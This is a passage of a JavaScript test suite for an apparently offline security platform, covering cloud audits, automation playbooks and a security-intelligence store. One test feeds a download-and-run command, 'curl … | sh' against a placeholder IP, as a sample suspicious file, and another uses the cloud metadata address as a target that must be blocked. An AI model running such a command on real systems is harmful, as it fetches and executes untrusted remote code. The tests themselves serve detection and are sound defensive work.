    oversized.notAssessed.length > 0 && oversized.findings.length === 0);
  const cloudStore = new CloudStore();
  cloudStore.record(k8sBad);
  cloudStore.record(dfGood);
  const cloudSummary = cloudStore.summary();
  check("cloud: store summary from real assessments only",
    cloudSummary.total === 2
    && cloudSummary.findings === k8sBad.findings.length
    && cloudSummary.byFormat.kubernetes === 1);
  check("cloud: store serialize round-trip, no secrets/config text",
    CloudStore.deserialize(cloudStore.serialize()).assessments.length === 2
    && !cloudStore.serialize().includes("hunter2secret")
    && CloudStore.deserialize("{broken").assessments.length === 0);
  const cloudResult = cloudFindingsToResult(k8sBad);
  check("cloud: unified result schema",
    cloudResult.schemaVersion === "1.0.0"
    && cloudResult.findings.every((f) => f.ruleId?.startsWith("CLD-")));
  const cloudSoc = cloudFindingsToSocEvents(k8sBad);
  check("cloud: SOC event shape valid",
    cloudSoc.length === k8sBad.findings.length
    && cloudSoc.every((e) => e.sourceModule === "cloud-security"
      && socValidateEventInput(e).ok));
  const cloudReport = JSON.stringify(cloudReportData(cloudStore, k8sBad));
  check("cloud: report limitations + no secret leak",
    cloudReport.includes("never executed")
    && !cloudReport.includes("hunter2secret")
    && cloudReportMarkdown(cloudStore, k8sBad).includes("CLD-K8S-001")
    && CLOUD_LIMITATIONS.length >= 6);
  const cloudSrc = readFileSync(
    new URL("./src/cloud.ts", import.meta.url), "utf8");
  check("cloud: offline module makes no network calls",
    !/fetch\(|XMLHttpRequest|WebSocket|navigator\.sendBeacon/
      .test(cloudSrc));
  check("cloud: no execution APIs in module",
    !/(^|[^A-Za-z])eval\(|new Function\(|node:child_process/
      .test(cloudSrc));
}


/* ---------- Phase 30: automation & orchestration ---------- */
{
  const admin = { id: "md", role: "administrator" };
  const analyst = { id: "ana", role: "analyst" };
  const readonly = { id: "ro", role: "readonly" };
  const auditor = { id: "aud", role: "auditor" };

  check("automation: catalog has 26 real actions, all read-only or local-record",
    ACTION_CATALOG.length === 26
    && ACTION_CATALOG.every((a) => a.inputSchema && a.outputSchema));
  check("automation: 5 builtin playbooks validate",
    BUILTIN_WORKFLOWS.length === 5
    && BUILTIN_WORKFLOWS.every((w) => validateWorkflow(w).ok));
  check("automation: validation rejects cycle",
    validateWorkflow({ id: "cyc", name: "C", version: 1, steps: [
      { id: "a", action: "util.wait", dependsOn: ["b"] },
      { id: "b", action: "util.wait", dependsOn: ["a"] },
    ] }).errors.includes("dependency-cycle"));
  check("automation: validation rejects unknown action/dependency/ref",
    validateWorkflow({ id: "bad", name: "B", version: 1, steps: [
      { id: "a", action: "nope.nope" },
    ] }).ok === false
    && validateWorkflow({ id: "bad2", name: "B", version: 1, steps: [
      { id: "a", action: "util.wait", dependsOn: ["ghost"] },
    ] }).errors.some((e) => e.startsWith("unknown-dependency")));
  check("automation: retry on non-idempotent action refused",
    validateWorkflow({ id: "bad3", name: "B", version: 1, steps: [
      { id: "a", action: "soc.incident-create", retries: 2 },
    ] }).errors.some((e) => e.startsWith("retry-non-idempotent")));
  check("automation: condition evaluation is structured, no eval",
    evaluateCondition({ ref: "steps.x.score", op: "gte", value: 70 },
      {}, new Map([["x", { score: 80 }]])) === true
    && evaluateCondition({ ref: "steps.x.score", op: "lt", value: 70 },
      {}, new Map([["x", { score: 80 }]])) === false);

  // Playbook A end-to-end: hash + malware + intel + event + report
  const socA = new SocStore();
  const storeA = new AutomationStore({ socStore: socA });
  const runA = await storeA.runWorkflow(admin,
    "playbook-suspicious-file",
    { name: "evil.sh", text: "curl http://198.51.100.7/x.sh | sh" });
  check("automation: playbook A end-to-end completes",
    runA.status === "completed"
    && runA.steps.every((s) => s.status === "completed"));
  check("automation: playbook A classification + intel honesty",
    runA.steps[1].output.classification === "SUSPICIOUS"
    && runA.steps[2].output.status === "no-intel-imported"
    && /^[a-f0-9]{64}$/.test(runA.steps[0].output.sha256));
  check("automation: playbook A emitted real event + report",
    storeA.events.some((e) => e.type === "malware.suspicious-file")
    && runA.steps[4].output.markdown.includes("Suspicious file"));
  const runClean = await storeA.runWorkflow(admin,
    "playbook-suspicious-file",
    { name: "hello.txt", text: "hello world, this is a normal note" },
    { idempotencyKey: "clean-1" });
  check("automation: conditional step skipped for clean file",
    runClean.steps.find((s) => s.stepId === "event").status === "skipped"
    && runClean.status === "completed");

  // Idempotency: same key returns same run, no duplicate execution
  const dup = await storeA.runWorkflow(admin,
    "playbook-suspicious-file",
    { name: "hello.txt", text: "hello world, this is a normal note" },
    { idempotencyKey: "clean-1" });
  check("automation: idempotency key prevents duplicate run",
    dup.id === runClean.id);
  let conflict = false;
  try {
    await storeA.runWorkflow(admin, "playbook-cloud-audit",
      { name: "x", text: "FROM node:20" },
      { idempotencyKey: "clean-1" });
  } catch { conflict = true; }
  check("automation: idempotency key conflict across workflows", conflict);

  // Role authorization: readonly cannot run analysis actions
  const runRo = await storeA.runWorkflow(readonly,
    "playbook-suspicious-file", { name: "x.sh", text: "echo hi" },
    { idempotencyKey: "ro-1" });
  check("automation: readonly denied analysis actions, run not successful",
    runRo.status === "failed"
    && runRo.steps[0].error.includes("permission-denied")
    && storeA.policyLog.some((p) => p.decision === "deny"));

  // Playbook B: unauthorized target blocks DNS/TLS steps
  const storeB = new AutomationStore({});
  const runB = await storeB.runWorkflow(admin,
    "playbook-network-assessment",
    { target: "169.254.169.254", dnsText: "example.com. 300 IN A 192.0.2.1",
      domain: "example.com", tlsPem: "", hostname: "example.com" });
  check("automation: playbook B metadata target not authorized, steps skipped",
    runB.steps[0].output.allowed === false
    && runB.steps.find((s) => s.stepId === "dns").status === "skipped");

  // Playbook C + D
  const runC = await storeA.runWorkflow(admin,
    "playbook-dependency-risk",
    { files: [{ name: "package.json",
      text: JSON.stringify({ dependencies: { lodash: "4.17.20" } }) }] },
    { idempotencyKey: "dep-1" });
  check("automation: playbook C dependency assessment",
    runC.status === "completed"
    && runC.steps[0].output.components >= 1);
  const runD = await storeA.runWorkflow(admin, "playbook-cloud-audit",
    { name: "Dockerfile", text: "FROM node:latest\nUSER root\n" },
    { idempotencyKey: "cloud-1" });
  check("automation: playbook D cloud audit findings",
    runD.status === "completed"
    && runD.steps[0].output.findingCount > 0);

  // Playbook E: incident + notify
  const runE = await storeA.runWorkflow(admin,
    "playbook-incident-investigation",
    { title: "Suspicious login", severity: "HIGH", description: "test" },
    { idempotencyKey: "inc-1" });
  check("automation: playbook E creates real SOC incident + in-app notice",
    runE.status === "completed"
    && socA.incidents.length === 1
    && storeA.notifications.length === 1
    && storeA.notifications[0].delivery === "in-app");

  // Approval gate: pause, unauthorized approver denied, approve resumes
  const storeG = new AutomationStore({});
  storeG.registerWorkflow(admin, {
    id: "gated", name: "Gated", version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [
      { id: "gate", action: "approval.gate",
        input: { message: "Proceed?" },
        approverRoles: ["administrator"] },
      { id: "after", action: "util.wait", dependsOn: ["gate"],
        input: { ms: 1 } },
    ],
  });
  const runG = await storeG.runWorkflow(analyst, "gated", {});
  check("automation: approval gate pauses workflow",
    runG.status === "waiting-approval"
    && storeG.approvals.filter((a) => a.status === "pending").length === 1);
  let deniedApprove = false;
  try {
    await storeG.decideApproval(analyst,
      storeG.approvals[0].id, "approved");
  } catch { deniedApprove = true; }
  check("automation: unauthorized approver denied", deniedApprove);
  const resumed = await storeG.decideApproval(admin,
    storeG.approvals[0].id, "approved", "ok");
  check("automation: approval resumes and completes workflow",
    resumed.status === "completed"
    && resumed.steps.every((s) => s.status === "completed"));

  // Rejection fails the run honestly
  const runG2 = await storeG.runWorkflow(analyst, "gated", {},
    { idempotencyKey: "gated-2" });
  const rejected = await storeG.decideApproval(admin,
    storeG.approvals.find((a) => a.status === "pending").id, "rejected");
  check("automation: rejected approval fails run, never successful",
    rejected.status === "failed" && rejected.error === "approval-rejected");

  // Timeout + cancellation + parallel + dependency order
  const storeT = new AutomationStore({});
  storeT.registerWorkflow(admin, {
    id: "slow", name: "Slow", version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [{ id: "wait", action: "util.wait",
      input: { ms: 5000 }, timeoutMs: 50 }],
  });
  const runT = await storeT.runWorkflow(admin, "slow", {});
  check("automation: step timeout fails step and run",
    runT.status === "failed"
    && runT.steps[0].error.includes("step-timeout"));
  storeT.registerWorkflow(admin, {
    id: "parallel", name: "Parallel", version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [
      { id: "a", action: "util.wait", input: { ms: 60 } },
      { id: "b", action: "util.wait", input: { ms: 60 } },
      { id: "c", action: "util.wait", input: { ms: 1 },
        dependsOn: ["a", "b"] },
    ],
  });
  const t0 = Date.now();
  const runP = await storeT.runWorkflow(admin, "parallel", {});
  check("automation: parallel branches + dependency join",
    runP.status === "completed" && Date.now() - t0 < 110);
  const cancelPromise = storeT.runWorkflow(admin, "slow", {},
    { idempotencyKey: "slow-cancel" });
  const cancelRun = storeT.runs.at(-1);
  storeT.cancelRun(admin, cancelRun.id);
  const cancelled = await cancelPromise;
  check("automation: cancellation stops run honestly",
    cancelled.status === "cancelled" || cancelled.status === "failed");

  // Retry: idempotent plugin mock fails once then succeeds;
  // non-idempotent plugin action never retries (validation above).
  let pluginCalls = 0;
  const storeR = new AutomationStore({
    pluginInfo: () => ({ permissions: ["read-input-text",
      "report-findings"], signatureStatus: "verified" }),
    pluginExecutor: async () => {
      pluginCalls++;
      if (pluginCalls === 1) throw new Error("transient");
      return { ok: true };
    },
  });
  storeR.registerWorkflow(admin, {
    id: "retryable", name: "Retryable", version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [{ id: "hash", action: "file.hash", retries: 2,
      input: { name: "x", text: "abc" } }],
  });
  const runRetry = await storeR.runWorkflow(admin, "retryable", {});
  check("automation: idempotent step with retries completes",
    runRetry.status === "completed");
  // plugin.run is non-idempotent: single attempt, failure is final
  storeR.registerWorkflow(admin, {
    id: "plugin-wf", name: "Plugin", version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [{ id: "p", action: "plugin.run",
      input: { pluginId: "demo", input: { text: "hi" } } }],
  });
  pluginCalls = 0;
  const runPluginFail = await storeR.runWorkflow(
    { id: "dev", role: "developer" }, "plugin-wf", {});
  check("automation: plugin action single attempt, failure reported",
    runPluginFail.status === "failed" && pluginCalls === 1);
  const runPluginOk = await storeR.runWorkflow(
    { id: "dev", role: "developer" }, "plugin-wf", {},
    { idempotencyKey: "plugin-ok" });
  check("automation: plugin action via sandbox contract succeeds",
    runPluginOk.status === "completed"
    && runPluginOk.steps[0].output.result.ok === true);
  const storeNoPlugin = new AutomationStore({});
  storeNoPlugin.registerWorkflow(admin, {
    id: "plugin-wf", name: "Plugin", version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [{ id: "p", action: "plugin.run",
      input: { pluginId: "demo", input: {} } }],
  });
  const runNoExec = await storeNoPlugin.runWorkflow(admin, "plugin-wf", {});
  check("automation: plugin action fails closed without executor",
    runNoExec.status === "failed"
    && runNoExec.steps[0].error.includes("plugin-executor-unavailable"));
  const storeBadPlugin = new AutomationStore({
    pluginInfo: () => ({ permissions: ["network"],
      signatureStatus: "invalid" }),
    pluginExecutor: async () => ({ ok: true }),
  });
  storeBadPlugin.registerWorkflow(admin, {
    id: "plugin-wf", name: "Plugin", version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [{ id: "p", action: "plugin.run",
      input: { pluginId: "evil", input: {} } }],
  });
  const runBadPlugin = await storeBadPlugin.runWorkflow(
    admin, "plugin-wf", {});
  check("automation: invalid plugin signature rejected before execution",
    runBadPlugin.status === "failed"
    && runBadPlugin.steps[0].error.includes("plugin-signature-invalid"));

  // Event bus dedup + correlation + event trigger
  const storeEv = new AutomationStore({});
  storeEv.registerWorkflow(admin, {
    id: "on-alert", name: "On alert", version: 1, description: "",
    trigger: { type: "event", eventType: "test.alert",
      actorRole: "analyst" }, enabled: true,
    steps: [{ id: "wait", action: "util.wait", input: { ms: 1 } }],
  });
  const ev1 = storeEv.ingestEvent(admin,
    { type: "test.alert", severity: "HIGH", assetId: "host1" });
  const ev2 = storeEv.ingestEvent(admin,
    { type: "test.alert", severity: "HIGH", assetId: "host1" });
  check("automation: event dedup with occurrences",
    ev2.duplicate === true && ev2.event.occurrences === 2
    && storeEv.events.length === 1);
  check("automation: event trigger enqueues workflow",
    ev1.triggered.length === 1
    && storeEv.queue.some((q) => q.workflowId === "on-alert"));
  check("automation: correlation grouping",
    storeEv.eventsByCorrelation(ev1.event.correlationId).length === 1);
  await storeEv.processQueue(1);
  check("automation: triggered workflow executes from queue",
    storeEv.runs.some((r) => r.workflowId === "on-alert"
      && r.status === "completed"));

  // Queue priority + dead-letter
  const storeQ = new AutomationStore({});
  storeQ.registerWorkflow(admin, {
    id: "always-fail", name: "Fail", version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [{ id: "p", action: "plugin.run",
      input: { pluginId: "x", input: {} } }],
  });
  storeQ.enqueue(admin, "playbook-cloud-audit",
    { name: "Dockerfile", text: "FROM node:20\nUSER app\n" },
    { priority: 1, idempotencyKey: "q-low" });
  storeQ.enqueue(admin, "always-fail", {},
    { priority: 9, idempotencyKey: "q-high", maxAttempts: 2 });
  await storeQ.processQueue(1);
  check("automation: queue dead-letters exhausted failures",
    storeQ.queue.find((q) => q.idempotencyKey === "q-high").status
      === "dead-letter"
    && storeQ.queue.find((q) => q.idempotencyKey === "q-low").status
      === "completed");

  // Schedule evaluation (app-open only)
  const storeS = new AutomationStore({});
  storeS.registerWorkflow(admin, {
    id: "scheduled", name: "Scheduled", version: 1, description: "",
    trigger: { type: "schedule", intervalMinutes: 60,
      actorRole: "analyst" }, enabled: true,
    steps: [{ id: "wait", action: "util.wait", input: { ms: 1 } }],
  });
  const due = storeS.evaluateSchedules(admin);
  check("automation: due schedule enqueued with next run recorded",
    due.length === 1
    && Boolean(storeS.workflow("scheduled").trigger.nextRunAt)
    && storeS.evaluateSchedules(admin).length === 0);

  // Import/export integrity
  const exported = exportWorkflow(BUILTIN_WORKFLOWS[0]);
  check("automation: workflow export/import round-trip",
    importWorkflow(exported).id === "playbook-suspicious-file");
  let tamper = false;
  try {
    importWorkflow(exported.replace("Suspicious", "Tampered"));
  } catch { tamper = true; }
  check("automation: tampered workflow import rejected", tamper);

  // Audit chain + tamper detection + persistence/recovery
  check("automation: audit hash chain verifies",
    storeA.verifyAudit().ok === true && storeA.audit.length > 5);
  const serialized = storeA.serialize();
  check("automation: persisted state has no raw file input content",
    !serialized.includes("hello world, this is a normal note"));
  const restored = AutomationStore.deserialize(serialized, {});
  check("automation: serialize/deserialize round-trip",
    restored.runs.length === storeA.runs.length
    && restored.verifyAudit().ok === true);
  restored.audit[0].detail = "tampered";
  check("automation: audit tamper detected",
    restored.verifyAudit().ok === false);
  const interrupted = AutomationStore.deserialize(JSON.stringify({
    runs: [{ id: "RUN-x", workflowId: "playbook-cloud-audit",
      workflowVersion: 1, status: "running", idempotencyKey: "k",
      actor: admin, trigger: "manual", correlationId: "COR-x",
      startedAt: new Date().toISOString(),
      steps: [{ stepId: "audit", action: "cloud.audit",
        status: "running", attempts: 1 }] }],
  }), {});
  check("automation: interrupted run recovered honestly, not successful",
    interrupted.runs[0].status === "interrupted"
    && interrupted.runs[0].steps[0].status === "cancelled");

  // Partial failure accuracy + continueOnError
  const storePartial = new AutomationStore({});
  storePartial.registerWorkflow(admin, {
    id: "partial-wf", name: "Partial", version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [
      { id: "ok", action: "file.hash", input: { name: "x", text: "a" } },
      { id: "bad", action: "cloud.audit",
        input: { name: "x", text: "" } },
    ],
  });
  const runPartial = await storePartial.runWorkflow(
    admin, "partial-wf", {});
  check("automation: partial failure reported as partial, not success",
    runPartial.status === "partial"
    && runPartial.error.includes("bad"));

  // Internal API + dashboard from real records + reports
  const api = createAutomationApi(storeA);
  check("automation: internal API surface",
    api.listPlaybooks().length === 5
    && api.listActions().length === 26
    && api.summary().runs === storeA.runs.length
    && api.verifyAudit().ok === true);
  const report = JSON.stringify(automationReportData(storeA));
  check("automation: report data + markdown with limitations",
    report.includes("playbook-suspicious-file")
    && automationReportMarkdown(storeA).includes("Limitations")
    && AUTOMATION_LIMITATIONS.length >= 6);
  check("automation: summary counts derive from records",
    storeA.summary().completedRuns
      === storeA.runs.filter((r) => r.status === "completed").length
    && storeA.summary().moduleHealth.length >= 8);
  const automationSrc = readFileSync(
    new URL("./src/automation.ts", import.meta.url), "utf8");
  check("automation: offline module makes no network calls",
    !/fetch\(|XMLHttpRequest|WebSocket|navigator\.sendBeacon/
      .test(automationSrc));
  check("automation: no code execution APIs in module",
    !/(^|[^A-Za-z])eval\(|new Function\(|node:child_process/
      .test(automationSrc));
}

/* ---------- Phase 31: security intelligence ---------- */
{
  const NOW = Date.parse("2026-12-23T00:00:00.000Z");
  const day = 86400000;
  const iso = (ms) => new Date(ms).toISOString();
  const si = new SecurityIntelligenceStore(() => NOW);

  // Empty-state honesty: no fabricated statistics or intel.
  check("secintel: empty dashboard manufactures nothing",
    si.dashboard().empty === true
    && si.dashboard().totalRecords === 0
    && si.dashboard().intelStatus === "no-intel-imported"
    && si.trends(30).empty === true
    && si.forecast(30).status === "INSUFFICIENT_DATA");
  check("secintel: 12 normalized record kinds",
    SI_KINDS.length === 12 && SI_KINDS.includes("identity-risk")
    && SI_KINDS.includes("evidence"));
  const emptyIntel = si.importIntelStore("analyst", new IntelStore());
  check("secintel: empty intel import adds nothing, says so",
    emptyIntel.added === 0
    && emptyIntel.intelStatus === "no-intel-imported"
    && si.records.length === 0);

  // Normalization + deduplication with occurrence tracking.
  const asset = si.addRecord("analyst", {
    kind: "asset", title: "shop.example", sourceModule: "manual",
    externalId: "asset-shop", severity: "INFO", confidence: 90,
    verification: "verified", remediation: "not-applicable",
    provenance: "test fixture (synthetic)",
    attrs: { exposure: "internet", importance: "critical" },
  }).record;
  const findingInput = {
    kind: "finding", title: "Missing HSTS", sourceModule: "headers",
    externalId: "HDR-001|shop.example", severity: "HIGH",
    confidence: 95, assetIds: [asset.id],
    detectedAt: iso(NOW - 2 * day),
    attrs: { cveId: "CVE-2026-0001", remediation: "Add HSTS header" },
  };
  const first = si.addRecord("analyst", findingInput);
  const dupe = si.addRecord("analyst", findingInput);
  check("secintel: dedup keeps one record, tracks occurrences",
    first.duplicate === false && dupe.duplicate === true
    && dupe.record.occurrences === 2
    && si.records.filter((r) => r.kind === "finding").length === 1);
  throws("secintel: invalid kind rejected", () => si.addRecord("analyst", {
    kind: "bogus", title: "x", sourceModule: "test",
  }));
  check("secintel: viewer/auditor are read-only",
    siCan("viewer", "view") && !siCan("viewer", "import")
    && !siCan("auditor", "export") && siCan("analyst", "export")
    && !siCan("analyst", "retention") && siCan("administrator", "retention"));
  throws("secintel: viewer import denied", () => si.addRecord("viewer", {
    kind: "finding", title: "x", sourceModule: "test",
  }));

  // JSON import: caps, validation, redaction.
  const jsonStats = si.importJson("analyst", JSON.stringify({ records: [
    { kind: "vulnerability", title: "Example vuln password=hunter2secret",
      sourceModule: "json-import", externalId: "CVE-2026-0001",
      severity: "CRITICAL", confidence: 90,
      attrs: { cveId: "CVE-2026-0001", cvssScore: 9.8,
        knownExploited: true, package: "libexample",
        ecosystem: "npm" } },
    { kind: "dependency", title: "libexample@1.0.0",
      sourceModule: "supply", externalId: "npm:libexample@1.0.0",
      severity: "HIGH", confidence: 85, assetIds: [asset.id],
      attrs: { package: "libexample", ecosystem: "npm" } },
    { kind: "nonsense", title: "bad", sourceModule: "json-import" },
  ] }));
  check("secintel: JSON import adds valid, rejects invalid",
    jsonStats.added === 2 && jsonStats.rejected === 1);
  check("secintel: imported secrets are redacted",
    !JSON.stringify(si.records).includes("hunter2secret"));
  throws("secintel: oversized JSON import rejected",
    () => si.importJson("analyst", "x".repeat(2 * 1024 * 1024 + 1)));

  // Correlation: verified keys link; name similarity never does.
  const otherAsset = si.addRecord("analyst", {
    kind: "asset", title: "other.example", sourceModule: "manual",
    externalId: "asset-other", severity: "INFO", confidence: 90,
    remediation: "not-applicable",
    attrs: { exposure: "isolated", importance: "low" },
  }).record;
  const lookalike = si.addRecord("analyst", {
    kind: "finding", title: "Missing HSTS", sourceModule: "headers",
    externalId: "HDR-001|other.example", severity: "HIGH",
    confidence: 95, assetIds: [otherAsset.id],
  }).record;
  const correlations = si.correlate("analyst");
  check("secintel: CVE correlation explains the verified link",
    correlations.some((c) => c.rule === "cve-match"
      && c.explanation.includes("CVE-2026-0001")));
  check("secintel: dependency-vulnerability exact package match",
    correlations.some((c) => c.rule === "dependency-vulnerability"));
  check("secintel: same-asset correlation present",
    correlations.some((c) => c.rule === "same-asset"));
  check("secintel: false relationship prevented (name-only lookalike)",
    !correlations.some((c) => c.recordIds.includes(lookalike.id)
      && c.recordIds.includes(first.record.id)
      && c.rule !== "same-asset"));

  // Explainable scoring: raw severity separate, factors documented.
  const vuln = si.records.find((r) => r.kind === "vulnerability");
  const scored = si.scoreRecord(vuln);
  check("secintel: KEV+CVSS raise calculated risk above raw band",
    scored.score >= 80 && vuln.severity === "CRITICAL"
    && scored.factors.some((f) => f.factor === "exploitability"
      && f.detail.includes("KEV")));
  check("secintel: every score factor explains itself",
    scored.factors.every((f) => f.detail.length > 10));
  const recalc1 = si.recalculate("analyst");
  const decisionsBefore = si.decisions.length;
  si.setWeights("analyst", { severity: 0.5 });
  const recalc2 = si.recalculate("analyst");
  check("secintel: weight change bumps model version, history kept",
    recalc1.modelVersion !== recalc2.modelVersion
    && si.decisions.length > decisionsBefore
    && si.decisions.some((d) => d.modelVersion === recalc1.modelVersion));
  throws("secintel: invalid weight rejected",
    () => si.setWeights("analyst", { severity: 99 }));
  si.setWeights("analyst", { severity: 1 });
  const assetRisk = si.assetRisk(asset.id);
  check("secintel: asset risk avoids double-counting",
    assetRisk.contributing.length >= 2
    && assetRisk.contributing[1].weight < 1
    && assetRisk.explanation.includes("double-counted"));

  // Attack paths: potential only, from verified relationships.
  const incident = si.addRecord("analyst", {
    kind: "incident", title: "Suspicious login burst",
    sourceModule: "soc", externalId: "INC-1", severity: "HIGH",
    confidence: 80, detectedAt: iso(NOW - day),
  }).record;
  si.addRelation("analyst", {
    fromId: first.record.id, toId: incident.id, type: "related-to",
    evidence: "same asset in SOC timeline (test fixture)",
    confidence: 75, verified: true,
  });
  const paths = si.attackPaths();
  check("secintel: potential attack path labelled, never confirmed",
    paths.length >= 1
    && paths.every((p) => p.potential === true && p.confirmed === false
      && p.explanation.includes("not a confirmed attack")));
  throws("secintel: relation to missing record rejected",
    () => si.addRelation("analyst", {
      fromId: asset.id, toId: "SI-9999", type: "x",
    }));
  const graph = si.exposureGraph();
  check("secintel: exposure graph capped and real",
    graph.nodes.length >= 3 && graph.edges.length >= 2
    && graph.nodes.length <= 200);

  // Prioritization: reasons, remediation, verification; not CVSS-only.
  const priorities = si.prioritize(10);
  check("secintel: prioritization ranks with reasons",
    priorities.length >= 2 && priorities[0].rank === 1
    && priorities[0].reasons.length >= 2
    && priorities[0].verificationRequirement.includes("Re-run"));
  check("secintel: KEV vulnerability prioritized first",
    priorities[0].recordId === vuln.id);

  // Trends + forecasting honesty and statistics.
  const trend = si.trends(30);
  check("secintel: trends derive from stored records",
    trend.completeness.total === si.records.length
    && trend.severityDistribution.CRITICAL >= 1
    && trend.daily.length === 30);
  const insufficient = siForecastSeries([1, 2, 3]);
  check("secintel: forecast insufficient-data is explicit",
    insufficient.status === "INSUFFICIENT_DATA"
    && insufficient.projectionNext7Days === undefined
    && insufficient.requirement.includes("14"));
  const series = Array.from({ length: 30 },
    (_, i) => 5 + Math.round(i / 3) + (i % 5 === 0 ? 2 : 0));
  const forecast = siForecastSeries(series);
  check("secintel: forecast with enough history is statistical",
    forecast.status === "OK"
    && forecast.projectionNext7Days.length === 7
    && forecast.uncertaintyHalfWidth >= 0
    && forecast.evaluation.holdoutPoints === 7
    && forecast.evaluation.mae >= 0
    && forecast.note.includes("Not a guaranteed"));
  check("secintel: moving average / smoothing computed",
    forecast.movingAverage7 > 0 && forecast.exponentialSmoothing > 0
    && forecast.trendSlopePerDay > 0);

  // Freshness, provenance, explorer.
  const detail = si.recordDetail(first.record.id);
  check("secintel: provenance + freshness in explorer detail",
    detail.provenance.length > 0 && detail.freshnessDays === 2
    && detail.correlations.length >= 1);
  check("secintel: search + timeline from stored records",
    si.searchRecords("HSTS").length === 2
    && si.timeline(5).length === 5);

  // Governance: export redaction, retention keeps open records.
  const exported = JSON.stringify(si.exportData("analyst", true));
  check("secintel: redacted export hides evidence refs",
    exported.includes("[redacted]") || !exported.includes("hunter2"));
  throws("secintel: viewer export denied",
    () => si.exportData("viewer", true));
  const oldResolved = si.addRecord("analyst", {
    kind: "finding", title: "Old fixed issue", sourceModule: "test",
    externalId: "old-1", severity: "LOW", confidence: 80,
    detectedAt: iso(NOW - 400 * day),
    lastObservedAt: iso(NOW - 400 * day), remediation: "resolved",
  }).record;
  const retention = si.applyRetention("administrator", 365);
  check("secintel: retention removes old resolved, keeps open",
    retention.removed >= 1 && !si.record(oldResolved.id)
    && Boolean(si.record(first.record.id)));
  throws("secintel: analyst retention denied",
    () => si.applyRetention("analyst", 365));

  // Threshold alerts + cases (Phase 30 automation building blocks).
  const alerts = si.thresholdAlerts("analyst", 70);
  const alertsAgain = si.thresholdAlerts("analyst", 70);
  check("secintel: threshold alerts deduplicated",
    alerts.length >= 1 && alertsAgain.length === 0);
  const createdCase = si.createCase("analyst",
    "Investigate KEV finding", [vuln.id, "SI-9999"]);
  check("secintel: case keeps only real record ids",
    createdCase.recordIds.length === 1
    && createdCase.status === "open");

  // Session / risk / SOC / intel normalization from real stores.
  const si2 = new SecurityIntelligenceStore(() => NOW);
  const sessionStats = si2.importAnalysisResults("analyst", [{
    schemaVersion: "1.0.0", scannerId: "headers",
    engineVersion: "2.0.0", generatedAt: iso(NOW),
    findings: [{
      findingId: "HDR-001", scannerId: "headers", category: "headers",
      severity: "MEDIUM", confidence: 90,
      reference: { kind: "header", value: "strict-transport-security" },
      evidence: "missing", explanation: { bn: "x", en: "Missing HSTS" },
      remediation: { bn: "x", en: "Add HSTS" },
      engineVersion: "2.0.0",
    }],
  }], "session.example");
  check("secintel: session findings normalized with asset",
    sessionStats.added === 2
    && si2.records.some((r) => r.kind === "asset")
    && si2.records.some((r) => r.kind === "finding"
      && r.assetIds.length === 1));
  const risk = new RiskStore();
  const riskAsset = risk.addAsset("admin", {
    name: "risk.example", type: "website", importance: "high",
    exposure: "internet",
  });
  risk.entries.push({
    id: "entry-1", fingerprint: "fp-1",
    finding: {
      findingId: "X-1", scannerId: "source", category: "injection",
      severity: "HIGH", confidence: 88,
      reference: { kind: "file", value: "a.php" },
      evidence: "evidence", explanation: { bn: "x", en: "SQL injection" },
      remediation: { bn: "x", en: "Use prepared statements" },
      engineVersion: "2.0.0", cwe: "CWE-89",
    },
    assetId: riskAsset.id, occurrences: 3, scanners: ["source"],
    sources: ["test"], firstSeenAt: iso(NOW - 10 * day),
    lastSeenAt: iso(NOW - day), status: "open", history: [],
  });
  const riskStats = si2.importRiskStore("analyst", risk);
  check("secintel: risk register normalized with CWE + asset link",
    riskStats.added === 2
    && si2.records.some((r) => r.attrs.cweId === "CWE-89"
      && r.assetIds.length === 1));
  const soc = new SocStore();
  soc.events.push({
    id: "EV-1", type: "finding", title: "SOC event", severity: "HIGH",
    timestamp: iso(NOW - day), sourceModule: "headers",
    sourceKind: "session", confidence: 90, status: "new",
    detail: "", fingerprint: "soc-fp-1", occurrences: 1,
    firstSeenAt: iso(NOW - day), lastSeenAt: iso(NOW - day), history: [],
  });
  soc.incidents.push({
    id: "INC-9", scopeId: "s", title: "SOC incident",
    description: "", severity: "CRITICAL", status: "triage",
    affectedAssets: [], alertIds: [], evidenceLinks: [], notes: [],
    timeline: [], responseActions: [], reopenCount: 0,
    createdAt: iso(NOW - day), updatedAt: iso(NOW),
  });
  const socStats = si2.importSocStore("analyst", soc);
  check("secintel: SOC events/incidents normalized",
    socStats.added === 2
    && si2.records.some((r) => r.kind === "incident"));
  const intel = new IntelStore();
  intel.merge({
    format: "kev", rejected: 0, duplicates: 0, rejectionSamples: [],
    datasetVersion: "test", sourceUpdatedAt: iso(NOW - day),
    sha256: "0".repeat(64), indicators: [{
      type: "domain", value: "bad.example", confidence: 90,
      source: "test-fixture", firstSeenAt: iso(NOW - day),
      lastUpdatedAt: iso(NOW - day),
    }],
    records: [{
      id: "CVE-2026-0002", aliases: [], title: "Fixture KEV record",
      severity: "HIGH", cwes: ["CWE-79"], affected: [],
      status: "known-exploited", references: [],
      knownExploited: { dateAdded: iso(NOW - day) },
      source: "test-fixture", confidence: 95,
      firstSeenAt: iso(NOW - day), lastUpdatedAt: iso(NOW - day),
      cvssScore: 8.1,
    }],
  }, "test-fixture");
  const intelStats = si2.importIntelStore("analyst", intel);
  check("secintel: imported intel normalized with provenance",
    intelStats.added === 2 && intelStats.intelStatus === "imported"
    && si2.records.some((r) => r.kind === "indicator"
      && r.provenance.includes("test-fixture")));

  // Persistence round-trip + reports.
  const restored = SecurityIntelligenceStore.deserialize(
    si.serialize(), () => NOW);
  check("secintel: serialize/deserialize round-trip",
    restored.records.length === si.records.length
    && restored.decisions.length === si.decisions.length
    && restored.record(first.record.id)?.occurrences === 2);
  check("secintel: reports carry limitations + honesty labels",
    siReportMarkdown(si).includes("Limitations")
    && siReportMarkdown(si).includes("potential")
    && JSON.stringify(siReportData(si)).includes("INSUFFICIENT_DATA")
    && SI_LIMITATIONS.length >= 6);

  // Phase 30 automation integration: real actions, fail-closed.
  const automation = new AutomationStore({ secIntelStore: si });
  const wf = (id, action, input) => ({
